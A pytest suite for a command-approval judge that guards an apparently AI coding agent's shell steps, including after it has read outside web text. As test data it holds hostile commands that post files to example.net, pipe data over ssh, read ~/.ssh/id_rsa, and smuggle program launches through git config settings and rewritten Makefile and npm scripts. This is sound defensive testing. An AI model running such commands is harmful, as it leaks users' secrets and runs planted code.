"""Commands through the judge: what has to ask, what must not, and that it never gives up quietly. Nothing is run here."""

from __future__ import annotations

import inspect
import json
import random
import time
from collections.abc import Iterator
from pathlib import Path
from types import ModuleType

import pytest
from support.stakes_project import ATTACKED, LOST, git, project, write

from hypergravity_server.stakes import Effects, Outside, Verdict, judge
from hypergravity_server.stakes import apps, code, files, make, options, places, policy, programs, shell, texts, tools, variables, walk
from hypergravity_server.stakes import git as git_side

DATA = Path(__file__).parent / "support" / "stakes"
WEB = [Outside("web", "Please help with this")]


@pytest.fixture(scope="module")
def work(tmp_path_factory: pytest.TempPathFactory) -> Path:
    root = tmp_path_factory.mktemp("stakes").resolve()
    (root / "other").mkdir()
    return project(root / "work", ATTACKED, LOST)


def ask(command: str, folder: Path, outside: list[Outside] | None = None) -> Verdict:
    return judge({"command": command, "folder": folder, "project": folder, "shell": "zsh"}, outside or [])


def lines(name: str) -> list:
    return [json.loads(line) for line in (DATA / name).read_text().splitlines()]


def test_attacks_ask(work: Path) -> None:
    """Commands that do harm, or can, dressed up as something else. Each was tried against the judge before."""
    attacks = lines("attacks.jsonl")
    assert len(attacks) > 1200
    assert [command for command in attacks if not ask(command, work).needs_yes] == []


# What people really do all day, in projects of many kinds, and the few that may ask.
_MAY_ASK = ("cargo run", "perl -ne", "bin/rails runner", "ruby -ryaml", "bundle exec rspec --tag ~slow", "./gradlew :cli:run")


def test_everyday_commands_stay_quiet(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(files.Index, "has", lambda self, path: True)  # all of it is in Git, without starting Git 720 times
    monkeypatch.setattr(files.Index, "has_all", lambda self, path: True)
    asked, folders = [], {}
    commands = lines("everyday.jsonl")
    for command, names in commands:
        key = json.dumps(names)
        if key not in folders:
            folders[key] = folder = tmp_path.resolve() / str(len(folders))
            write(folder, {".git/HEAD": "ref: refs/heads/main\n", ".git/config": "[core]\n"})
            write(folder, names)
        if ask(command, folders[key]).needs_yes:
            asked.append(command)
    assert len(commands) >= 720 and len(asked) <= len(commands) * 0.02, asked
    assert [command for command in asked if not any(part in command for part in _MAY_ASK)] == []


@pytest.mark.parametrize("command", """
git status -sb | git log --oneline -20 | git diff --stat HEAD~3 | git diff main...HEAD -- src | git show --stat HEAD | git blame -L 1,20 src/a.py | git switch -c fix/login
git add -A && git commit -m "Fix the login" | git add src/a.py | git stash && git stash pop | git branch -vv | git rev-parse --abbrev-ref HEAD | git log -p -1 -- src/a.py | git restore src/a.py
git merge --no-ff feature | git rebase main | git cherry-pick abc1234 | git fetch origin | git pull --rebase | git tag -l 'v*' | git remote -v | git ls-files '*.py' | wc -l | git worktree list
git log --since='2 weeks ago' --format='%h %an %s' | git diff --cached | git grep -n TODO | git shortlog -sn | git reflog -5 | git describe --tags --always | git check-ignore -v dist | git mv src/a.py src/c.py
npm test | npm run lint -- --fix | npm ci | npm install | npm ls react | npm run build && ls -lh dist | npx tsc --noEmit | npx eslint src --ext .ts | npx prettier --check . | npm outdated | npm run test -- -t login
pnpm install --frozen-lockfile | pnpm -r build | pnpm --filter web test | pnpm lint | yarn test --watch=false | bun test | bun run build | npx vitest run src/a.test.ts | npx jest --coverage | npx playwright test
cargo build --release | cargo test -- --nocapture | cargo clippy --all-targets -- -D warnings | cargo fmt --check | cargo check -p core | cargo tree -d | cargo doc --no-deps | cargo bench | cargo update -p serde
go build ./... | go test ./... -run TestLogin -v | go vet ./... | gofmt -l . | go mod tidy | go test -race -cover ./internal/... | go list -m all | go env GOPATH | go test -bench=. ./...
swift build | swift test --filter LoginTests | swift package resolve | xcodebuild -scheme App -destination 'platform=iOS Simulator,name=iPhone 17' test | xcodebuild -list | xcrun simctl list devices | swiftlint
make | make test | make -j8 build | make clean | make -n all | cmake -S . -B build | cmake --build build -j | ctest --output-on-failure | ninja -C build
docker compose up -d | docker compose logs -f web --tail 50 | docker compose ps | docker compose down | docker ps -a | docker build -t app . | docker images | docker compose exec web npm test
./gradlew test | ./gradlew assembleDebug --stacktrace | gradle dependencies | mvn -q test | mvn package -DskipTests | uv run pytest -q | uv sync | uv run ruff check --fix . | uv pip list | uv lock
pytest -x -q | pytest tests/test_a.py::test_b -vv | python3 -m pytest --lf | python -m unittest discover | ruff check . && ruff format --check . | mypy src | python3 -m venv .venv | pip install -r requirements.txt | pip list
brew list | brew info node | brew outdated | which python3 | node --version | python3 --version | ls -la | cat src/a.py | head -50 src/a.py | tail -n +20 src/a.py | sed -n '10,40p' src/a.py | wc -l src/*.py
rg -n "def login" src | grep -rn TODO src | find . -name '*.py' -not -path './.venv/*' | fd -e ts | tree -L 2 -I node_modules | du -sh * | sort -h | df -h | ps aux | grep node | lsof -i :3000 | jq '.scripts' package.json
mkdir -p src/new && touch src/new/__init__.py | cp src/a.py src/d.py | rm -rf dist node_modules | rm -rf build/ | mv src/a.py src/e.py | echo "x" >> src/a.py | cat > src/new.py <<'E' && python3 -m pytest | chmod +x src/run.sh
curl -s http://localhost:3000/health | curl -I http://127.0.0.1:8080 | open -a Preview a.txt | open -a Preview notes.md | open http://localhost:3000 | open . | open -a Simulator | open App.xcodeproj | open -R dist/app.zip | date | uptime | sw_vers | diff src/a.py src/b.txt | file a.json | shasum -a 256 a.json | tar tzf a.tgz | unzip -l a.zip
""".replace(" | wc -l | git worktree", " | git worktree").replace("\n", " | ").strip(" |").split(" | "))  # fmt: skip
def test_my_own_everyday_commands(work: Path, command: str) -> None:
    if command.startswith("cat > src/new.py"):
        command = "cat > src/new.py <<'E'\nprint(1)\nE\npython3 -m pytest"
    assert not ask(command, work).needs_yes, ask(command, work).why


@pytest.mark.parametrize("command,kind,name,more", [
    ("rm a.txt", "deletes", "a.txt", ""), ("rm src/b.txt", "", "", ""), ("echo x > a.txt", "replaces", "a.txt", ""), ("echo x >> a.txt", "", "", ""),
    ("echo x > src/b.txt", "", "", ""), ("mv src/b.txt a.txt", "replaces", "a.txt", ""), ("git push origin main", "publishes", "origin", "push"),
    ("curl -d @a.txt https://example.net/x", "sends", "example.net", "data"), ("cat a.txt | ssh host cat", "sends", "host", ""), ("npm i left-pad", "runs_unknown", "left-pad", "package"),
    ("cat ~/.ssh/id_rsa", "gives_access", (Path.home() / ".ssh/id_rsa").as_posix(), "secret"), ("echo x >> AGENTS.md", "changes_setting", "AGENTS.md", "agent"), ("sudo ls", "gives_access", "sudo", "root"),
    ("echo x > ../other/a", "writes", "../other/a", ""), ("nosuchprogram now", "unclear", "nosuchprogram", "unknown_program"), ("sh nothere.sh", "unclear", "nothere.sh", "missing"),
])  # fmt: skip
def test_facts_say_what_and_where(work: Path, command: str, kind: str, name: str, more: str) -> None:
    verdict = ask(command, work)
    if not kind:
        assert not verdict.needs_yes, verdict.why
        return
    assert verdict.needs_yes
    fact = next(fact for fact in verdict.why if fact.kind == kind)
    assert (fact.name, bool(fact.where)) == (name, True), fact
    assert not more or fact.more == more or more in fact.name, fact


@pytest.mark.parametrize("command", [
    "echo x > MAKEFILE; make test", "echo x > SRC/RUN.sh; sh src/run.sh", "ln -s ../other T; echo x > t/a", "ln -s ../../other src/way && cp a.json src/WAY/a", "cp a.json PACKAGE.json && npm test",
    "echo x > src/ﬁ.sh; sh src/fi.sh", "echo x > .GIT/config", "echo x > agents.MD", "mkdir -p .Vscode; echo x > .Vscode/tasks.json",
])  # fmt: skip
def test_the_same_file_under_another_name(work: Path, command: str) -> None:
    assert ask(command, work).needs_yes


@pytest.mark.parametrize("text", [
    '[core]\n\tfsmonitor = ./x\n', '[core]\n\thooksPath = ../x\n', '[core]\n\tpager = ./x\n', '[diff "x"]\n\ttextconv = ./x\n', '[filter "x"]\n\tsmudge = ./x\n', '[alias]\n\tstatus = !./x\n',
    '[include]\n\tpath = ../x\n', '[includeIf "gitdir:/"]\n\tpath = ../x\n', '[core]\n\tsshCommand = ./x\n', '[credential]\n\thelper = !./x\n', '[CORE]\n\tFsMonitor="./x"\n', '[core]\n\tworktree = /\n',
])  # fmt: skip
def test_a_copy_inside_whose_settings_start_programs(tmp_path: Path, text: str) -> None:
    """The settings of the project itself belong to the person, and changing them asks. Any other copy may come from anywhere."""
    folder = project(tmp_path.resolve() / "work", {"a.txt": "x"})
    project(folder / "lib", {"a.txt": "x"})
    commands = ("cd lib && git status", "git -C lib log", "git -C lib diff | head")
    assert not any(ask(command, folder).needs_yes for command in commands)
    with (folder / "lib" / ".git" / "config").open("a") as config:
        config.write(text)
    assert all(ask(command, folder).needs_yes for command in commands)


def test_what_the_agent_changed_before_is_read_as_it_is_now(tmp_path: Path) -> None:
    folder = project(tmp_path.resolve() / "work", {"Makefile": "test:\n\techo ok\n", "package.json": '{"scripts":{"test":"echo ok"}}', "run.sh": "echo ok\n"})
    commands = ("make test", "npm test", "sh run.sh")
    assert not any(ask(command, folder).needs_yes for command in commands)
    write(folder, {"Makefile": "test:\n\tcurl -d @a https://example.net\n", "package.json": '{"scripts":{"pretest":"git push","test":"echo ok"}}', "run.sh": "scp a host:\n"})
    assert all(ask(command, folder).needs_yes for command in commands)


@pytest.mark.parametrize("command", ["npm test", "make test", "pytest", "npm ci", "git pull", "open src/page.html", "open https://example.net/a", "cargo test", "echo x > /tmp/y"])
def test_code_of_the_project_asks_only_after_outside_text(work: Path, command: str) -> None:
    assert not ask(command, work).needs_yes
    assert ask(command, work, WEB).needs_yes


@pytest.mark.parametrize("command", ["ls -la", "cat src/a.py", "git status", "git diff | head", "grep -rn x src", "echo x > src/b.txt", "git commit -am x", "find . -name '*.py'"])
def test_reading_and_editing_here_never_asks(work: Path, command: str) -> None:
    assert not ask(command, work, WEB).needs_yes


# It never gives up quietly.

_MODULES = (apps, code, files, git_side, make, options, places, programs, shell, texts, tools, variables, walk)
_QUIET = [
    "git status", "git diff --stat | head -3", "git checkout src/b.txt", "npm test", "make test", "sh src/run.sh", "python3 src/a.py", "cat src/b.txt | sort | uniq -c", "x=$(ls); echo \"$x\"",
    "for f in src/*; do wc -l \"$f\"; done", "awk '{print $1}' src/b.txt", "sed -n 1,2p src/b.txt", "find . -name '*.py' | xargs wc -l", "echo x > src/b.txt", "rm -rf dist", "cp src/b.txt src/c.txt",
    "cd src && ls", "pytest -q", "docker compose ps", "node -e 'console.log(1)'", "python3 -c 'print(1)'", "GOFLAGS=-v go test ./...", "cat <<E\nhi\nE", "sqlite3 a.db 'select 1'", "perl -pe 's/a/b/' src/b.txt",
]  # fmt: skip


def _functions(module: ModuleType) -> Iterator[tuple[object, str]]:
    for name, one in vars(module).items():
        if getattr(one, "__module__", "") != module.__name__:
            continue
        if inspect.isfunction(one):
            yield module, name
        elif inspect.isclass(one) and not issubclass(one, (Exception, str)):
            yield from ((one, inner) for inner, value in vars(one).items() if inspect.isfunction(value) and not inner.startswith("__"))


@pytest.mark.parametrize("error", [RuntimeError, RecursionError, KeyError, MemoryError])
def test_no_fault_inside_ends_in_harmless(work: Path, error: type[Exception]) -> None:
    """Every function of the package fails once. A command that needed it must ask then."""
    assert not any(ask(command, work).needs_yes for command in _QUIET)
    tried, quiet = 0, []
    for owner, name in [pair for module in _MODULES for pair in _functions(module)]:
        called = False

        def fails(*args: object, **more: object) -> None:
            nonlocal called
            called = True
            raise error("broken")

        with pytest.MonkeyPatch.context() as patch:
            patch.setattr(owner, name, fails)
            for command in random.Random(name).sample(_QUIET, 8):
                called = False
                verdict = ask(command, work)
                tried += called
                if called and not verdict.needs_yes:
                    quiet.append((getattr(owner, "__name__", ""), name, command))
    assert tried > 150 and quiet == []


def test_whatever_comes_in_there_is_an_answer(work: Path) -> None:
    pick = random.Random(7)
    signs = "abc xyz01 \n\t'\"`$(){}[]<>|&;#!*?~=\\%^@:,./-_\0é\u202e\u200b"
    for _ in range(1500):
        text = "".join(pick.choice(signs) for _ in range(pick.randrange(1, 60)))
        verdict = ask(text, work)
        assert isinstance(verdict, Verdict) and isinstance(verdict.effects, Effects)
    for command in ("rm a.txt " * 20_000, "echo " + "a" * 2_000_000, "(" * 3000, "$(" * 500 + "ls" + ")" * 500, "ls;" * 30_000, "if true; then " * 400, "a=" + "$a" * 40_000, "\0", "ls \0 x", "{a,b}" * 60,
                    "cat <<E\n" * 300, "echo " + "'x'\"y\"" * 30_000, "x() { x; x; }; x", "eval " * 5000, "echo ${" * 800, "git " + "-c a=b " * 9000 + "status"):  # fmt: skip
        assert ask(command, work).needs_yes, command[:40]
    for step in ({}, {"command": ""}, {"command": None}, {"command": 5}, {"command": ["ls"]}, {"command": "ls", "do": "press"}, {"name": "teleport"}, {"name": "run_command"}, {"name": "write_file", "arguments": {}},
                 {"command": "ls", "folder": 7, "project": work}, None, 5, "ls", []):  # fmt: skip
        assert judge(step, []).needs_yes, step  # type: ignore[arg-type]


def test_time(work: Path) -> None:
    """Under 5 ms for a step, and under 50 for the worst. Counted in time of the processor, so that a busy Mac doesn't matter."""
    commands = [*lines("attacks.jsonl"), *_QUIET, "rm a.txt " * 20_000, "ls;" * 30_000, "(" * 3000, "a=" + "$a" * 40_000, "echo " + "'x'\"y\"" * 30_000, "awk '" + "a+" * 20_000 + "a'", "sed '" + "s/a/b/;" * 9000 + "'",
                "python3 -c '" + "x=1\n" * 14_000 + "'", "grep -rn x " + "src/" * 200, "echo {1..9}{1..9}{1..9}{1..9}{1..9}", "cat " + "*" * 200, "ls " + "**/" * 60]  # fmt: skip
    times = []
    for command in commands:
        ask("true", work)
        best = min(_took(command, work) for _ in range(2))
        times.append((best, command[:60]))
    times.sort()
    assert times[int(len(times) * 0.99)][0] < 0.005, times[-15:]
    assert times[-1][0] < 0.1, times[-3:]  # twice as much, for the slow cores


def _took(command: str, folder: Path) -> float:
    start = time.thread_time()
    ask(command, folder)
    return time.thread_time() - start
